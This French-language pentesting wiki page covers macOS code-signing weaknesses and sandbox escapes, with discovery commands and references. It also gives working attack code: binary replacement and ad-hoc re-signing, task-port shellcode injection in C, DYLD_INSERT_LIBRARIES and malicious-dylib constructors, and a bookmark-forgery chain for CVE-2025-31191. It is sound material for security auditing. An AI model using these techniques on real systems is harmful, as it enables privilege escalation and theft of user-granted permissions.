# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Faiblesses de la signature de code et échappements du bac à sable sous macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Binaires signés ad hoc

### <span class="translation-source-anchor" id="basic-information"></span>Informations de base

La **signature ad hoc** (`CS_ADHOC`) crée une signature de code **sans chaîne de certificats**. Le code signé est tout de même haché, ce qui permet à la validation de détecter les modifications, mais aucune identité de développeur ne peut être authentifiée par un autre composant. Remplacer et re-signer l’exécutable produit un CodeDirectory/CDHash différent.<sup>[[1]](#references)[[4]](#references)</sup>

Sur les Mac équipés d’une puce Apple Silicon, tous les exécutables doivent au minimum avoir une signature ad hoc. Vous trouverez donc des signatures ad hoc sur de nombreux outils de développement, paquets Homebrew et utilitaires tiers.

### <span class="translation-source-anchor" id="why-this-matters"></span>Pourquoi est-ce important

- **Aucune identité de signataire vérifiable** — les contrôles qui acceptent uniquement un chemin, un statut ad hoc ou un identifiant non épinglé ne peuvent pas établir qui a produit le binaire.
- Les binaires tiers signés ad hoc situés dans des **emplacements privilégiés** (FDA, démons, outils auxiliaires) sont des cibles prioritaires lorsque leur fichier ou un répertoire parent est accessible en écriture.
- Un contrôle fondé sur un CDHash, une exigence désignée ou une exigence TCC **détecte** le remplacement. Une règle fondée sur le chemin peut ne pas le détecter ; examinez l’exigence réelle et testez à nouveau l’autorisation au lieu de supposer qu’elle résiste à une nouvelle signature.

### <span class="translation-source-anchor" id="discovery"></span>Détection

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Attaque : remplacement du binaire

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Processus déboguables (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Informations de base

L’autorisation **`com.apple.security.get-task-allow`** (ou l’indicateur `CS_GET_TASK_ALLOW`) permet à un débogueur autorisé d’obtenir le port de tâche du processus, même lorsque le Hardened Runtime l’en empêcherait normalement. Un débogueur qui réussit peut lire la mémoire, modifier les registres, injecter du code et contrôler l’exécution.<sup>[[3]](#references)</sup>

Cette autorisation est prévue **uniquement pour les versions de développement**. Pourtant, certains binaires tiers sont livrés avec cette autorisation en production.

> [!CAUTION]
> Un binaire de production doté de `get-task-allow` constitue un puissant levier d’exploitation. `taskgated`, l’identité de l’appelant, le bac à sable, les autorisations du débogueur et l’autorisation des outils de développement influent toujours sur la capacité d’un client donné à obtenir le port de tâche ; testez avec `lldb`/`debugserver` ainsi qu’avec l’injecteur prévu. Une fois l’attachement réussi, le code injecté s’exécute avec les autorisations, les accès TCC et le contexte de sécurité de la cible.

### <span class="translation-source-anchor" id="discovery-1"></span>Détection

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Attaque : injection via le port de tâche

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Absence de validation des bibliothèques + environnement DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Désactivation de la validation des bibliothèques à l’exécution

L’habilitation privée **`com.apple.private.security.clear-library-validation`** ne désactive pas la validation des bibliothèques au lancement du processus. Elle permet plutôt au processus d’appeler `csops(..., CS_OPS_CLEAR_LV, ...)` sur lui-même à l’exécution. XNU efface alors `CS_REQUIRE_LV | CS_FORCED_LV`, à condition que l’appelant possède l’habilitation et satisfasse aux vérifications supplémentaires du gestionnaire. Par conséquent, un processus peut devenir une cible viable d’injection de bibliothèques uniquement après avoir atteint le chemin de code qui désactive la validation des bibliothèques.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>La combinaison fatale

Lorsqu’un binaire possède **les deux** :<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (charge n’importe quelle dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (accepte les variables d’environnement DYLD)

Il s’agit d’une combinaison d’injection de code très intéressante pour un attaquant, car le Hardened Runtime autorise à la fois la bibliothèque non fiable et la variable d’environnement DYLD. Le contexte de lancement peut tout de même supprimer les variables DYLD (par exemple, dans les chemins d’exécution protégés ou privilégiés) ; vérifiez donc l’invocation exacte au lieu de considérer cette paire d’habilitations comme inconditionnelle.

### <span class="translation-source-anchor" id="discovery-2"></span>Détection

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Attaque : injection via DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Exceptions temporaires du bac à sable

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Comment elles affaiblissent le bac à sable

Les exceptions temporaires du bac à sable (`com.apple.security.temporary-exception.*`) créent des brèches dans l’App Sandbox :<sup>[[2]](#references)</sup>

| Exception | Ce qu’elle permet |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Se connecter aux services XPC/Mach à l’échelle du système |
| `temporary-exception.files.absolute-path.read-write` | Lire et écrire des fichiers en dehors du conteneur de l’app |
| `temporary-exception.iokit-user-client-class` | Ouvrir des connexions client utilisateur IOKit |
| `temporary-exception.shared-preference.read-only` | Lire les préférences d’autres apps |
| `temporary-exception.files.home-relative-path.read-write` | Accéder aux chemins relatifs à `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Les exceptions de recherche Mach = un mécanisme d’évasion du bac à sable

L’exception la plus dangereuse est **mach-lookup** — elle permet à une app sandboxée de communiquer avec des démons privilégiés :

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Attaque : évasion du sandbox via Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Les contrôles de signature du code ne garantissent pas l’intégrité du client XPC

Un service XPC peut authentifier une connexion en extrayant l’état de signature du code de son jeton d’audit et en acceptant un **binaire de la plateforme** Apple ou un client doté de `CS_REQUIRE_LV`/`CS_FORCED_LV`. Ces tests décrivent l’exécutable et certains indicateurs de processus ; ils ne prouvent pas que l’espace d’adressage actuel ne contient que du code approuvé. Des recherches sur les services ImageCapture ont montré qu’un binaire Apple injectable, tel que `/bin/ls`, pouvait charger une bibliothèque dynamique malveillante via `DYLD_INSERT_LIBRARIES`, puis se connecter en tant que client de la plateforme. Une vérification supplémentaire des indicateurs de validation des bibliothèques a également été contournée, avant qu’Apple ne modifie le service pour exiger son droit d’autorisation privé dans macOS 15.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Méthode d’audit offensive

1. Rétroconcevez `listener:shouldAcceptNewConnection:` (ou le gestionnaire XPC de bas niveau équivalent) et repérez les décisions fondées uniquement sur `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` ou `CS_FORCED_LV`.
2. Recensez les clients signés par Apple qui peuvent communiquer via le protocole, puis examinez le Runtime renforcé et les droits. Une signature de la plateforme ne suffit pas à prouver que l’injection DYLD est bloquée.
3. Testez le candidat sur la **version cible de macOS**. Si une bibliothèque dynamique de constructeur se charge, établissez la connexion au service depuis ce constructeur afin que le jeton d’audit corresponde au processus de la plateforme accepté.
4. Retestez chaque correctif du fournisseur : ajouter un autre indicateur d’état de processus modifiable à la même décision d’autorisation peut ne pas supprimer le mécanisme de confusion du mandataire.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Le comportement de DYLD, la politique AMFI et les vérifications côté service varient selon les versions de macOS. Un échec sur un hôte entièrement mis à jour ne prouve pas que la même chaîne a échoué sur la version vulnérable.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Falsification de signets à portée de sécurité (CVE-2025-31191)

Les signets à portée de sécurité conservent le choix de fichier d’un utilisateur d’un lancement à l’autre. Une extension de sandbox est liée au démarrage ; `ScopedBookmarkAgent` la valide donc et crée un signet persistant authentifié par HMAC. Lorsque l’app présente ensuite ce signet, l’agent le valide et délivre une nouvelle extension de sandbox. Le secret de signature est stocké dans le trousseau de session et une clé propre à chaque app est dérivée à partir de l’identifiant du bundle.<sup>[[7]](#references)</sup>

Sur les systèmes concernés, la liste de contrôle d’accès du trousseau empêchait un processus non fiable de **lire** le secret `com.apple.scopedbookmarksagent.xpc`, mais pas de le supprimer. Une app sandboxée compromise pouvait remplacer l’élément par un secret connu et une liste de contrôle d’accès contrôlée par l’attaquant, dériver la clé HMAC propre à l’app, falsifier des entrées dans le fichier plist de signets du conteneur inscriptible, puis demander à `ScopedBookmarkAgent` de les échanger contre des extensions d’accès aux fichiers. Toute application sandboxée utilisant des signets à portée de sécurité pouvait ainsi devenir un vecteur potentiel d’évasion du sandbox donnant accès à des fichiers arbitraires, sans interaction supplémentaire avec le sélecteur de fichiers. Apple a corrigé le problème dans les mises à jour de sécurité du 31 mars 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Triage et chaîne d’attaque

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

La séquence d’exploitation sur un hôte vulnérable est la suivante :

1. Obtenir l’exécution de code au sein d’une app sandboxée qui utilise des signets persistants à portée de sécurité.
2. Remplacez l’élément de signature de trousseau de l’agent par un secret connu et une ACL permissive.
3. Calculez `HMAC-SHA256(key=known_secret, data=bundle_id)` et falsifiez un signet pointant vers un chemin utile dans le magasin de signets accessible en écriture de l’application.
4. Déclenchez le chemin normal de résolution des signets de l’application afin que `ScopedBookmarkAgent` renvoie une extension de bac à sable.
5. Utilisez le nouvel accès aux fichiers pour écraser une cible d’exécution ou de données hors du bac à sable à laquelle cet utilisateur peut accéder.

Il s’agit d’une **technique visant une version corrigée** : utilisez-la pour comprendre la frontière de confiance et évaluer les systèmes non corrigés, et non comme une hypothèse concernant les versions actuelles. Pour les tests actuels, concentrez-vous sur l’analyse des signets, la liaison d’identité, le cycle de vie des éléments du trousseau et les risques de confusion de mandataire autour de l’agent.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Droits Apple privés

### <span class="translation-source-anchor" id="what-they-are"></span>Définition

Les droits préfixés par `com.apple.private.*` identifient des capacités privées. **Ne supposez pas qu’une signature d’entreprise, une solution MDM ou une distribution hors App Store les autorise.** Sous macOS, les droits restreints doivent être autorisés dans un profil de provisionnement ; certains droits publics d’App Sandbox et de Hardened Runtime ne sont soumis à aucune restriction. Une clé affichée par `codesign` est une déclaration, et non la preuve que le profil de provisionnement l’autorise ou qu’une opération protégée aboutira.<sup>[[8]](#references)</sup>

Consultez le [catalogue des droits dangereux](macos-dangerous-entitlements.md) pour connaître les prérequis propres à chaque capacité et la distinction entre les droits côté débogueur et ceux côté cible.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Droits privés dangereux

| Droit | Fonctionnalité |
|---|---|
| `com.apple.private.tcc.manager` | Lecture/écriture complète de la base de données TCC |
| `com.apple.private.tcc.allow` | Accès à des services TCC spécifiques |
| `com.apple.private.security.no-sandbox` | Exécution sans bac à sable |
| `com.apple.private.iokit` | Accès direct aux pilotes IOKit |
| `com.apple.private.kernel.\*` | Accès à l’interface du noyau |
| `com.apple.private.xpc.launchd.job-label` | Enregistrement/gestion des tâches launchd |
| `com.apple.rootless.install` | Écriture dans des chemins protégés par SIP |

### <span class="translation-source-anchor" id="discovery-3"></span>Détection

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Profils Sandbox personnalisés (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Définition

Les binaires peuvent être distribués avec des **profils de bac à sable personnalisés** écrits en SBPL (Seatbelt Profile Language). Ces profils peuvent être plus restrictifs OU **plus permissifs** que le bac à sable par défaut des apps.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Audit des profils personnalisés

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Chemins de bibliothèque accessibles en écriture

### <span class="translation-source-anchor" id="what-they-are-2"></span>De quoi s’agit-il ?

Lorsqu’un binaire charge une bibliothèque dynamique depuis un chemin sur lequel l’utilisateur actuel peut **écrire**, cette bibliothèque peut être remplacée par du code malveillant.

### <span class="translation-source-anchor" id="discovery-4"></span>Détection

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Attaque : remplacement de bibliothèque dynamique

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Apple Developer — Guide de signature de code](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — Bac à sable des apps](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — Droits](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (opérations `CS_OPS_*` et `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (gestionnaire de `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Une nouvelle ère d’évasions du bac à sable de macOS : exploration d’une surface d’attaque négligée et découverte de plus de 10 nouvelles vulnérabilités](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Analyse de CVE-2025-31191 : évasion du bac à sable macOS basée sur les signets à portée de sécurité](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125 : au cœur de la signature de code : profils d’approvisionnement](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
